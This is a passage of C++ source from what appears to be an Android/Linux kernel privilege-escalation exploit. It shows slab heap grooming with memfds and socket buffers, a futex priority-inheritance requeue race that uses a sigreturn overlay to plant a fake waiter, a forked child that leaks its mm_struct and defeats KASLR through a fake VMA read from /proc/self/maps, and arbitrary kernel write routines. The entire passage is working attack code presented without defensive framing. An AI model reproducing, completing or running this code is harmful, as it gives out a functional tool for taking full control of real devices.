        }
        setsockopt(shaping[0], SOL_SOCKET, SO_SNDBUF, &sndbuf, sizeof(sndbuf));

        struct iovec iov {};
        iov.iov_base = skb_buffer.get();
        iov.iov_len = reclaim_message_bytes;
        struct msghdr msg {};
        msg.msg_iov = &iov;
        msg.msg_iovlen = 1;

        const ssize_t shaped = sendmsg(shaping[0], &msg, 0);
        if (shaped != static_cast<ssize_t>(reclaim_message_bytes)) {
            pr_warning("[select-spray] shaping sendmsg ret=%zd errno=%d\n", shaped, errno);
        }
        if (user_page_capture) {
            /* Consume the shaping SKB's order-3 frag during prefill rather
             * than leaving a fresh free order-3 page in the buddy list ahead
             * of the target slab. */
            close(shaping[0]);
            close(shaping[1]);
        }
        if (g_heap.reclaim_senders.empty()) create_reclaim_pool();
        kernel::pin_to_core(static_cast<size_t>(main_cpu()));
        for (int32_t i = 0; i < 4; i++) sched_yield();
        if (!user_page_capture) {
            /* Original 4.14 release sequence: free every pre object and all
             * but one post object, plus one object per spray/prepare slab,
             * before the prefill burst. */
            for (size_t i = 0; i < g_heap.pre_memfds.size(); i++) {
                if (g_heap.pre_memfds[i] >= 0) {
                    close(g_heap.pre_memfds[i]);
                    g_heap.pre_memfds[i] = -1;
                }
            }
            for (size_t i = 0; i + 1 < g_heap.post_memfds.size(); i++) {
                if (g_heap.post_memfds[i] >= 0) {
                    close(g_heap.post_memfds[i]);
                    g_heap.post_memfds[i] = -1;
                }
            }
            for (size_t i = 0; i < g_heap.spray_memfds.size(); i += mm_objs_per_slab) {
                if (g_heap.spray_memfds[i] >= 0) {
                    close(g_heap.spray_memfds[i]);
                    g_heap.spray_memfds[i] = -1;
                }
            }
            for (size_t i = 0; i < g_heap.prepare_memfds.size(); i += mm_objs_per_slab) {
                if (g_heap.prepare_memfds[i] >= 0) {
                    close(g_heap.prepare_memfds[i]);
                    g_heap.prepare_memfds[i] = -1;
                }
            }
            close(shaping[0]);
            close(shaping[1]);
            for (int32_t i = 0; i < 4; i++) sched_yield();
        }

        std::vector<int32_t> reclaim_fds;
        if (g_heap.reclaim_fd[0] >= 0) reclaim_fds.push_back(g_heap.reclaim_fd[0]);
        for (int32_t fd : g_heap.reclaim_senders) {
            if (fd >= 0) reclaim_fds.push_back(fd);
        }
        auto send_reclaim_burst = [&](size_t target) -> size_t {
            if (reclaim_fds.empty()) return 0;
            std::vector<unsigned char> active(reclaim_fds.size(), 1);
            size_t count = 0;
            bool progress = true;
            while (count < target && progress) {
                progress = false;
                for (size_t i = 0; i < reclaim_fds.size() && count < target; i++) {
                    if (!active[i]) continue;
                    errno = 0;
                    const ssize_t sent = sendmsg(reclaim_fds[i], &msg, MSG_DONTWAIT);
                    if (sent == static_cast<ssize_t>(reclaim_message_bytes)) {
                        count++;
                        progress = true;
                    } else {
                        active[i] = 0;
                    }
                }
            }
            return count;
        };

        /* Pre-create the per-CPU switching threads before the target slab is
         * released so their kernel allocations cannot disturb the order-3
         * lists during the capture window. */
        if (user_page_capture) start_ping_hold_workers();
        /* Drain existing high-order blocks while the target slab is still
         * pinned by leak_memfd. */
        const size_t prefilled = send_reclaim_burst(post_prefill);
        if (prefilled < post_prefill) {
            pr_warning("[select-spray] reclaim prefill=%zu/%zu\n",
                       prefilled, post_prefill);
        }
        /* The prefill consumed the warmed kmalloc-4k head objects.  Warm the
         * head cache again while the target is still pinned so the first
         * post-free send cannot allocate a new kmalloc-4k slab (and steal the
         * freshly freed target page) before its order-3 frag is allocated. */
        if (!user_page_capture) {
            const size_t warmed_heads = warm_skb_header_caches(skb_buffer.get());
            if (warmed_heads < reclaim_msgs_target * 2) {
                pr_warning("[select-spray] post-prefill warmed heads=%zu/%zu\n",
                           warmed_heads, reclaim_msgs_target * 2);
            }
        }
        /* Collision discovery allocates and frees many task_struct/kernel
         * slabs after the burst.  Drain Unmovable order-3/order-4 blocks once
         * more while the target slab is still pinned so its order-3 and
         * order-4 buddies are held by queued SKBs when it is released. */
        if (user_page_capture) drain_unmovable_order3(512);
        void *predrain_map = nullptr;
        if (user_page_capture) {
            if (!prepare_capture_pages(capture_bytes)) {
                cleanup_heap_state(true);
                return 0;
            }
            predrain_map = predrain_movable_pages();
            if (!predrain_map) {
                cleanup_heap_state(true);
                return 0;
            }
        }
        if (user_page_capture) {
            /* The leak child's object sits at slot `slot` in the freshly
             * allocated target slab.  Exactly the last `slot` pre children and
             * the first `mm_objs_per_slab - 1 - slot` post children share
             * that slab; free only those memfds so neighbouring slabs stay
             * allocated and cannot coalesce with the target's order-3 buddy. */
            /* Free one object from 15 full spray slabs before touching the
             * target.  The 15th freeze drains the previous 14 to the node
             * partial list (>= min_partial), while the remaining spray and
             * prepare slabs provide enough later freezes to force the empty
             * target slab to be unfrozen and discarded to the buddy
             * allocator. */
            for (size_t i = 0, done = 0;
                 i < g_heap.spray_memfds.size() && done < 15;
                 i += mm_objs_per_slab, done++) {
                if (g_heap.spray_memfds[i] >= 0) {
                    close(g_heap.spray_memfds[i]);
                    g_heap.spray_memfds[i] = -1;
                }
            }
            const size_t slot = static_cast<size_t>(
                    (leaked - base) / abi.mm_struct_stride);
            const size_t pre_in_slab = std::min(slot, g_heap.pre_memfds.size());
            const size_t post_in_slab = slot < mm_objs_per_slab
                    ? std::min(mm_objs_per_slab - 1 - slot,
                               g_heap.post_memfds.size())
                    : 0;
            pr_info("[select-spray] target slot=%zu pre_in_slab=%zu post_in_slab=%zu\n",
                    slot, pre_in_slab, post_in_slab);
            for (size_t i = g_heap.pre_memfds.size() - pre_in_slab;
                 i < g_heap.pre_memfds.size(); i++) {
                if (g_heap.pre_memfds[i] >= 0) {
                    close(g_heap.pre_memfds[i]);
                    g_heap.pre_memfds[i] = -1;
                }
            }
            for (size_t i = 0; i < post_in_slab; i++) {
                if (g_heap.post_memfds[i] >= 0) {
                    close(g_heap.post_memfds[i]);
                    g_heap.post_memfds[i] = -1;
                }
            }
            /* The leak child's object is the last live object in the target
             * slab.  Exit/reap it on this CPU so the slab becomes empty only
             * now. */
            if (g_heap.leak_exit_fd >= 0) {
                const char release = 1;
                (void) write(g_heap.leak_exit_fd, &release, 1);
                close(g_heap.leak_exit_fd);
                g_heap.leak_exit_fd = -1;
            }
            if (g_heap.leak_child_pid > 0) {
                pid_t w = 0;
                do {
                    w = waitpid(g_heap.leak_child_pid, nullptr, 0);
                } while (w < 0 && errno == EINTR);
                g_heap.leak_child_pid = -1;
            }
            /* Wake pre-created user threads on every allowed CPU so any
             * kernel idle/worker that borrowed the leak child's mm as a lazy
             * active_mm switches to a user mm and drops that last reference,
             * without allocating or freeing order-3 task slabs at this
             * critical moment. */
            trigger_ping_hold_workers();
        }
        if (g_heap.leak_memfd >= 0) {
            pr_info("[select-spray] closing leak_memfd=%d fcntl=%d\n",
                    g_heap.leak_memfd, fcntl(g_heap.leak_memfd, F_GETFD));
            errno = 0;
            int cr = close(g_heap.leak_memfd);
            pr_info("[select-spray] close leak_memfd ret=%d errno=%d\n", cr, errno);
            g_heap.leak_memfd = -1;
        }
        if (use_ctl_page) {
            /* Free one object from each full spray/prepare slab.  These slabs
             * stay partial, but their frees fill the per-CPU partial list and
             * force unfreeze_partials() to discard the now-empty target slab
             * from the CPU partial list to the buddy allocator. */
            for (size_t i = 0; i < g_heap.spray_memfds.size(); i += mm_objs_per_slab) {
                if (g_heap.spray_memfds[i] >= 0) {
                    close(g_heap.spray_memfds[i]);
                    g_heap.spray_memfds[i] = -1;
                }
            }
            for (size_t i = 0; i < g_heap.prepare_memfds.size(); i += mm_objs_per_slab) {
                if (g_heap.prepare_memfds[i] >= 0) {
                    close(g_heap.prepare_memfds[i]);
                    g_heap.prepare_memfds[i] = -1;
                }
            }
            if (!capture_payload_in_user_pages(skb_buffer.get(), capture_bytes)) {
                pr_warning("[select-spray] user page payload capture failed\n");
                if (predrain_map) munmap(predrain_map, kPixel2PredrainMaxBytes);
                cleanup_heap_state(true);
                return 0;
            }
            const bool ctl_blocked = release_ctl_page_sender();
            if (!ctl_blocked) {
                pr_warning("[select-spray] ctl order-3 page capture failed\n");
            }
            if (predrain_map) munmap(predrain_map, kPixel2PredrainMaxBytes);
        } else {
            for (size_t i = 0; i < g_heap.spray_memfds.size(); i += mm_objs_per_slab) {
                if (g_heap.spray_memfds[i] >= 0) {
                    close(g_heap.spray_memfds[i]);
                    g_heap.spray_memfds[i] = -1;
                }
            }
            for (size_t i = 0; i < g_heap.prepare_memfds.size(); i += mm_objs_per_slab) {
                if (g_heap.prepare_memfds[i] >= 0) {
                    close(g_heap.prepare_memfds[i]);
                    g_heap.prepare_memfds[i] = -1;
                }
            }
            const size_t reclaimed = send_reclaim_burst(reclaim_msgs_target);
            if (reclaimed < reclaim_msgs_target) {
                pr_warning("[select-spray] reclaim messages=%zu/%zu\n",
                           reclaimed, reclaim_msgs_target);
            }
        }
        /* The target page is now held by the reclaim SKBs.  Reap the parked
         * zombies; this releases their task_struct/sighand/signal slabs. */
        reap_children(g_heap.pre_children);
        reap_children(g_heap.post_children);
        pr_info("[select-spray] payload ready base=0x%zx +%lldms\n", base, elapsed_ms());

        for (size_t i = 0; i < g_heap.prepare_children.size(); i++) {
            if (g_heap.prepare_memfds[i] >= 0) {
                close(g_heap.prepare_memfds[i]);
                g_heap.prepare_memfds[i] = -1;
            }
            if (g_heap.prepare_children[i] > 0) {
                kill_and_reap(g_heap.prepare_children[i]);
                g_heap.prepare_children[i] = 0;
            }
        }
        return base;
    }

    void *sigreturn_write_waiter_thread(void *arg) {
        auto *race = static_cast<race::PiRace *>(arg);
        support::disable_rseq_for_thread();
        const int32_t tid = static_cast<int32_t>(syscall(SYS_gettid));
        race->waiter_tid.store(tid);

        if (support::futex_op(&race->chain_futex, FUTEX_LOCK_PI, 0,
                              nullptr, nullptr, 0) != 0) {
            pr_error("sigwrite waiter lock chain errno=%d\n", errno);
        }
        race->waiter_ready.store(1);
        while (!race->owner_started.load()) {
            usleep(1000);
        }
        struct timespec timeout {};
        clock_gettime(CLOCK_MONOTONIC, &timeout);
        const uint32_t wait_ms =
                session::g_exploit_session.profile.race_route_wait_ms();
        timeout.tv_sec += static_cast<time_t>(wait_ms / 1000);
        timeout.tv_nsec += static_cast<long>(wait_ms % 1000) * 1000000L;
        if (timeout.tv_nsec >= 1000000000L) {
            timeout.tv_sec++;
            timeout.tv_nsec -= 1000000000L;
        }
        race->waiter_waiting.store(1);
        support::futex_op(&race->wait_futex, FUTEX_WAIT_REQUEUE_PI, 0,
                          &timeout, &race->target_futex, 0);
        pr_info("sigwrite waiter post-futex\n");

        const PendingSelect pending = g_pending;
        pr_info("sigwrite installing handler\n");
        route::sigreturn_stack::sigreturn_install();
        pr_info("sigwrite handler installed\n");
        auto &overlay = route::sigreturn_stack::state().overlay;
        memset(overlay, 0, sizeof(overlay));
        const size_t o = static_cast<size_t>(
                session::g_exploit_session.profile.sigreturn_layout()
                        .waiter_off.value_or(current_abi().default_waiter_off));
        if (o + 0x50 <= sizeof(overlay)) {
            put64(overlay, o + 0x00, pending.value);
            put64(overlay, o + 0x08, 0);
            put64(overlay, o + 0x10, pending.target);
            put64(overlay, o + 0x18, pending.value);
            put64(overlay, o + 0x20, 0);
            put64(overlay, o + 0x28, pending.target);
            put64(overlay, o + 0x30, 0);
            put64(overlay, o + 0x38, pending.fake_lock);
            put32(overlay, o + 0x40, static_cast<uint32_t>(FAKE_WAITER_PRIO));
            put64(overlay, o + 0x48, 0);
        }
        route::sigreturn_stack::sigreturn_fire();

        race->consumer_go.store(1);
        uint64_t spins = 0;
        while (race->consumer_go.load() != 0 && spins < 2000000000ULL) {
#if defined(__aarch64__)
            __asm__ volatile("yield" ::: "memory");
#endif
            spins++;
        }
        const int32_t calls = race->consumer_calls.load();
        const int32_t successes = race->consumer_success.load();
        pr_info("sigwrite consumer calls=%d success=%d\n", calls, successes);
        if (calls > 0 && successes > 0) {
            race->route_status = route::RouteStatus{.code = route::ROUTE_OK};
        } else {
            race->route_status = route::RouteStatus{
                .code = route::ROUTE_RETRYABLE, .step = 33, .error_number = 0};
        }
        race->route_done.store(1);
        support::futex_op(&race->chain_futex, FUTEX_UNLOCK_PI, 0,
                          nullptr, nullptr, 0);
        while (!race->owner_chain_done.load()) usleep(1000);
        return nullptr;
    }

    bool run_select_race(session::ExploitSession &session,
                         const PendingSelect &pending,
                         bool join_workers = true) {
        race::PiRace &race = session.race;
        const bool abi44 = current_abi().is_linux_4_4;
        if (race.waiter_owner.joinable() || race.owner_owner.joinable() ||
            race.consumer_owner.joinable()) {
            support::fail_stop_dirty_race("sigwrite reset with live PI workers", EBUSY);
        }
        race.wait_futex = 0;
        race.target_futex = 0;
        race.chain_futex = 0;
        race.waiter_ready.store(0, std::memory_order_relaxed);
        race.waiter_waiting.store(0, std::memory_order_relaxed);
        race.owner_started.store(0, std::memory_order_relaxed);
        race.owner_chain_done.store(0, std::memory_order_relaxed);
        race.owner_stop.store(0, std::memory_order_relaxed);
        race.route_done.store(0, std::memory_order_relaxed);
        race.waiter_tid.store(0, std::memory_order_relaxed);
        race.consumer_go.store(0, std::memory_order_relaxed);
        race.consumer_stop.store(0, std::memory_order_relaxed);
        race.consumer_calls.store(0, std::memory_order_relaxed);
        race.consumer_success.store(0, std::memory_order_relaxed);
        race.consumer_inflight.store(0, std::memory_order_relaxed);
        race.consumer_delay_usec = 0;
        race.main_cpu = main_cpu();
        race.consumer_cpu = consumer_cpu();
        race.request = nullptr;
        race.route_status = route::RouteStatus{.code = route::ROUTE_RETRYABLE};
        g_pending = pending;

        int32_t error = race.consumer_owner.start(race::consumer_thread, &race);
        if (error == 0) error = race.owner_owner.start(race::owner_thread, &race);
        if (error == 0) error = race.waiter_owner.start(sigreturn_write_waiter_thread, &race);
        if (error != 0) {
            pr_warning("sigwrite PI thread creation failed errno=%d\n", error);
            race.consumer_stop.store(1);
            race.owner_stop.store(1);
            if (race.owner_owner.joinable()) (void) race.owner_owner.join();
            if (race.consumer_owner.joinable()) (void) race.consumer_owner.join();
            return false;
        }

        while (!race.waiter_waiting.load() || !race.owner_started.load()) {
            usleep(1000);
        }
        usleep(session.profile.race_setup_settle_us());
        if (abi44) {
            /* The waiter sets waiter_waiting just before entering futex_wait.
             * If CMP_REQUEUE_PI runs before its futex_q is queued it returns
             * 0 and no stale pi_blocked_on is installed, so retry until the
             * waiter is actually requeued (expected -EDEADLK from the PI
             * chain cycle). */
            long requeue_ret = 0;
            for (int32_t requeue_tries = 0; requeue_tries < 500; requeue_tries++) {
                errno = 0;
                requeue_ret = support::futex_op(
                        &race.wait_futex, FUTEX_CMP_REQUEUE_PI, 1,
                        reinterpret_cast<void *>(1), &race.target_futex, 0);
                if (requeue_ret != 0 || errno != 0) break;
                usleep(1000);
            }
            (void) requeue_ret;
        } else {
            errno = 0;
            (void) support::futex_op(&race.wait_futex, FUTEX_CMP_REQUEUE_PI, 1,
                                     reinterpret_cast<void *>(1),
                                     &race.target_futex, 0);
        }
        /* Keep the main thread off the waiter's CPU until the consumer has
         * consumed the stale sigreturn waiter on the waiter's kernel stack;
         * otherwise a wakeup/preemption on that CPU can reuse the kernel stack
         * below pt_regs while the chain is dereferencing it. */
        int32_t moved_cpu = -1;
        const int32_t cpu_total = static_cast<int32_t>(sysconf(_SC_NPROCESSORS_ONLN));
        if (abi44 && cpu_total > 2) {
            int32_t wait_cpu = (main_cpu() + 2) % cpu_total;
            if (wait_cpu == consumer_cpu()) wait_cpu = (wait_cpu + 1) % cpu_total;
            if (wait_cpu != main_cpu()) {
                kernel::pin_to_core(static_cast<size_t>(wait_cpu));
                moved_cpu = wait_cpu;
            }
        }

        struct timespec started {};
        clock_gettime(CLOCK_MONOTONIC, &started);
        constexpr double kWriteRouteTimeoutMs = 30000;
        while (!race.route_done.load()) {
            if (runtime_time::runtime_elapsed_ms(&started) >= kWriteRouteTimeoutMs) {
                pr_warning("sigwrite route_done timeout\n");
                break;
            }
            usleep(abi44 ? 10000 : 1000);
        }
        race.consumer_stop.store(1);
        race.owner_stop.store(1);
        const bool ok = race.route_done.load() &&
                        race.route_status.code == route::ROUTE_OK;
        if (!join_workers) {
            /* The caller may have overwritten its mm->mmap; do not let pthread
             * join free thread stacks through VMA lookups. Threads are already
             * stopping (consumer/owner leave); the leak child parks forever. */
            usleep(20000);
            if (moved_cpu >= 0) kernel::pin_to_core(static_cast<size_t>(main_cpu()));
            return ok;
        }
        const int32_t waiter_error =
                race.waiter_owner.joinable() ? race.waiter_owner.join() : 0;
        const int32_t owner_error =
                race.owner_owner.joinable() ? race.owner_owner.join() : 0;
        const int32_t consumer_error =
                race.consumer_owner.joinable() ? race.consumer_owner.join() : 0;
        if (waiter_error || owner_error || consumer_error || !race.route_done.load()) {
            pr_warning("sigwrite race teardown error waiter=%d owner=%d consumer=%d done=%d\n",
                       waiter_error, owner_error, consumer_error,
                       race.route_done.load());
            if (moved_cpu >= 0) kernel::pin_to_core(static_cast<size_t>(main_cpu()));
            return false;
        }
        if (moved_cpu >= 0) kernel::pin_to_core(static_cast<size_t>(main_cpu()));
        return ok;
    }

    bool join_select_race_workers(session::ExploitSession &session) {
        race::PiRace &race = session.race;
        int32_t error = 0;
        if (race.waiter_owner.joinable()) error |= race.waiter_owner.join();
        if (race.owner_owner.joinable()) error |= race.owner_owner.join();
        if (race.consumer_owner.joinable()) error |= race.consumer_owner.join();
        return error == 0;
    }

    bool leak_current_mm(uintptr_t *mm_out) {
        install_exit_thread_handler();
        int32_t cpu_count = static_cast<int32_t>(sysconf(_SC_NPROCESSORS_ONLN));
        if (cpu_count <= 0) cpu_count = 1;
        auto *ks = lsprivilege::kernelsnitch::context_init(
                current_abi().mm_struct_stride, MM_ORDER,
                static_cast<size_t>(cpu_count),
                KERNELSNITCH_COLLISIONS, 0, static_cast<size_t>(main_cpu()));
        if (!ks) return false;
        lsprivilege::kernelsnitch::context_find_collisions(ks);
        if (!lsprivilege::kernelsnitch::context_has_collisions(ks)) {
            lsprivilege::kernelsnitch::context_destroy(ks);
            return false;
        }
        const int32_t rc = lsprivilege::kernelsnitch::context_scan(ks);
        uintptr_t val = lsprivilege::kernelsnitch::context_result(ks);
        lsprivilege::kernelsnitch::context_destroy(ks);
        kernel::pin_to_core(static_cast<size_t>(main_cpu()));
        val |= static_cast<uintptr_t>(0xf) << 56;
        if (rc != 0 || val == static_cast<uintptr_t>(-1) ||
            val < KERNELSNITCH_IDENTITY_START || val >= DIRECT_MAP_END) {
            pr_warning("own mm leak failed rc=%d val=0x%zx\n", rc, val);
            return false;
        }
        *mm_out = val;
        pr_info("own mm_struct=0x%zx\n", val);
        return true;
    }

    bool read_maps_words(uint32_t *word0, uint32_t *word1,
                         bool *looks_unmodified = nullptr) {
        char buf[1024]{};
        support::UniqueFd fd(open("/proc/self/maps", O_RDONLY | O_CLOEXEC));
        if (!fd.valid()) {
            pr_warning("leak maps open errno=%d\n", errno);
            return false;
        }
        const ssize_t n = read(fd.get(), buf, sizeof(buf) - 1);
        if (n <= 0) {
            pr_warning("leak maps read errno=%d\n", errno);
            return false;
        }
        buf[n] = 0;
        if (looks_unmodified) {
            *looks_unmodified = strstr(buf, "1111222233334444") == nullptr &&
                    strstr(buf, "5555666677778888") == nullptr;
        }
        auto parse_dev = [&](const char *magic, uint32_t *out) -> bool {
            const char *line = strstr(buf, magic);
            if (!line) return false;
            const char *p = strchr(line, ' ');
            if (!p) return false;
            while (*p == ' ') p++;
            /* perms */
            const char *q = strchr(p, ' ');
            if (!q) return false;
            p = q + 1;
            while (*p == ' ') p++;
            /* pgoff */
            q = strchr(p, ' ');
            if (!q) return false;
            p = q + 1;
            while (*p == ' ') p++;
            unsigned int major = 0, minor = 0;
            if (sscanf(p, "%x:%x", &major, &minor) != 2) return false;
            *out = (static_cast<uint32_t>(major) << 20) |
                   (static_cast<uint32_t>(minor) & ((1u << 20) - 1u));
            return true;
        };
        if (!parse_dev("1111222233334444", word0)) {
            pr_warning("leak maps missing low VMA: %.240s\n", buf);
            return false;
        }
        if (!parse_dev("5555666677778888", word1)) {
            pr_warning("leak maps missing high VMA\n");
            return false;
        }
        return true;
    }

    void leak_child_main(int write_fd) {
        session::ExploitSession &session = session::g_exploit_session;
        LeakIpc ipc{};
        uintptr_t value = 0;
        uintptr_t spray_mm = 0;
        uintptr_t own_mm = 0;
        uintptr_t page = 0;
        uint32_t low = 0, high = 0;
        uint64_t binfmt = 0;
        const uintptr_t link_base = KIMAGE_TEXT_BASE;
        const uintptr_t link_elf =
                link_base + static_cast<uintptr_t>(current_abi().elf_format_off);
        uintptr_t slide = 0;
        {
            const bool mm_ok = leak_current_mm(&own_mm);
            pr_info("[select-spray] own-mm leak done; clearing collision threads\n");
            terminate_extra_threads();
            if (!mm_ok) {
                pr_warning("leak child own mm leak failed\n");
                goto out_ipc;
            }
        }
        g_leak_owner_mm = own_mm;
        page = prepare_kernel_page(
                PageMode::Leak, 0, false, false, 0, 0, &value, &spray_mm);
        if (!page || !value || !spray_mm) {
            pr_warning("leak child page prepare failed\n");
            goto out_ipc;
        }
        {
            const PendingSelect pending{
                .target = own_mm,  /* mm->mmap at offset 0 */
                .value = value,    /* fake VMA 1 */
                .fake_lock = g_heap.fake_lock,
                .fake_w0 = g_heap.fake_w0,
                .fake_task = g_heap.fake_task,
            };
            bool mapped = false;
            for (int32_t attempt = 1; attempt <= 3; attempt++) {
                if (!run_select_race(session, pending, false)) {
                    pr_warning("leak child sigreturn write failed\n");
                    goto out_ipc;
                }
                bool unmodified = false;
                if (read_maps_words(&low, &high, &unmodified)) {
                    mapped = true;
                    break;
                }
                if (!unmodified) {
                    pr_warning("leak child maps parse failed with fake VMA present\n");
                    goto out_ipc;
                }
                pr_warning("leak child write attempt %d produced no fake VMA; retrying\n",
                           attempt);
                if (!join_select_race_workers(session)) {
                    pr_warning("leak child race worker join failed\n");
                    goto out_ipc;
                }
                usleep(20000);
            }
            if (!mapped) {
                pr_warning("leak child sigreturn write exhausted retries\n");
                goto out_ipc;
            }
        }
        binfmt = static_cast<uint64_t>(low) |
                 (static_cast<uint64_t>(high) << 32);
        if (binfmt < 0xffffff8000000000ULL ||
            static_cast<uintptr_t>(binfmt) < link_elf) {
            pr_warning("leak child bad binfmt=0x%llx low=%08x high=%08x\n",
                       static_cast<unsigned long long>(binfmt), low, high);
            goto out_ipc;
        }
        slide = static_cast<uintptr_t>(binfmt) - link_elf;
        if ((slide & 0x1fffffULL) != 0) {
            pr_warning("leak child unaligned slide=%016zx binfmt=%016llx\n",
                       static_cast<size_t>(slide),
                       static_cast<unsigned long long>(binfmt));
            goto out_ipc;
        }
        ipc.ok = 1;
        ipc.image_base = link_base + slide;
        ipc.mm_hint = own_mm;
        pr_success("leak child binfmt=%016llx slide=%016zx base=%016zx\n",
                   static_cast<unsigned long long>(binfmt),
                   static_cast<size_t>(slide),
                   static_cast<size_t>(ipc.image_base));
out_ipc:
        if (write(write_fd, &ipc, sizeof(ipc)) != static_cast<ssize_t>(sizeof(ipc))) {
            pr_warning("leak child ipc write failed errno=%d\n", errno);
        }
        close(write_fd);
        close_parked_leak_child_fds();
        /* Fallback: never exit while mm->mmap may still reference the payload. */
        for (;;) pause();
    }

    bool do_select_write(session::ExploitSession &session, uintptr_t target,
                         uintptr_t fixed_value, bool value_from_fops,
                         bool include_fops, uintptr_t image_base,
                         uintptr_t mm_hint, route::SelectWriteResult *result) {
        uintptr_t value = 0;
        uintptr_t mm_addr = 0;
        const uintptr_t page_base = prepare_kernel_page(
                PageMode::Normal, fixed_value, value_from_fops, include_fops,
                image_base, mm_hint, &value, &mm_addr);
        if (!page_base || !value) return false;
        const PendingSelect pending{
            .target = target,
            .value = value,
            .fake_lock = g_heap.fake_lock,
            .fake_w0 = g_heap.fake_w0,
            .fake_task = g_heap.fake_task,
        };
        if (!run_select_race(session, pending)) return false;
        if (result) {
            result->page_base = page_base;
            result->value = value;
            result->fake_fops = g_heap.fake_fops;
        }
        return true;
    }
} // namespace

namespace lsprivilege::route {
    Status select_stack_leak_kaslr(session::ExploitSession &session,
                                   SelectLeakResult *result) {
#if defined(__ANDROID__)
        if (!result) return false;
        int32_t fds[2] = {-1, -1};
        if (pipe(fds) != 0) {
            pr_warning("select leak pipe failed errno=%d\n", errno);
            return false;
        }
        const pid_t child = fork();
        if (child < 0) {
            pr_warning("select leak fork failed errno=%d\n", errno);
            close(fds[0]);
            close(fds[1]);
            return false;
        }
        if (child == 0) {
            close(fds[0]);
            leak_child_main(fds[1]);
            _exit(1);
        }
        close(fds[1]);
        LeakIpc ipc{};
        ssize_t got = 0;
        while (static_cast<size_t>(got) < sizeof(ipc)) {
            const ssize_t n = read(fds[0],
                                   reinterpret_cast<char *>(&ipc) + got,
                                   sizeof(ipc) - static_cast<size_t>(got));
            if (n <= 0) break;
            got += n;
        }
        close(fds[0]);
        if (got != static_cast<ssize_t>(sizeof(ipc)) || !ipc.ok) {
            pr_warning("select leak child failed got=%zd ok=%d\n", got, ipc.ok);
            (void) kill(child, SIGKILL);
            int32_t st = 0;
            while (waitpid(child, &st, 0) < 0 && errno == EINTR) {
            }
            return false;
        }
        result->ok = true;
        result->image_base = ipc.image_base;
        result->mm_hint = ipc.mm_hint;
        result->helper_pid = child;
        (void) session;
        return true;
#else
        (void) session;
        (void) result;
        return false;
#endif
    }

    Status select_stack_write(session::ExploitSession &session,
                              uintptr_t target, uintptr_t fixed_value,
                              bool value_from_fops, bool include_fops,
                              uintptr_t image_base, uintptr_t mm_hint,
                              SelectWriteResult *result) {
#if defined(__ANDROID__)
        return do_select_write(session, target, fixed_value, value_from_fops,
                               include_fops, image_base, mm_hint, result);
#else
        (void) session;
        (void) target;
        (void) fixed_value;
        (void) value_from_fops;
        (void) include_fops;
        (void) image_base;
        (void) mm_hint;
        (void) result;
        return false;
#endif
    }

    void select_stack_release_page() {
#if defined(__ANDROID__)
        cleanup_heap_state(true);
#else
        g_heap.active = false;
#endif
    }
} // namespace lsprivilege::route
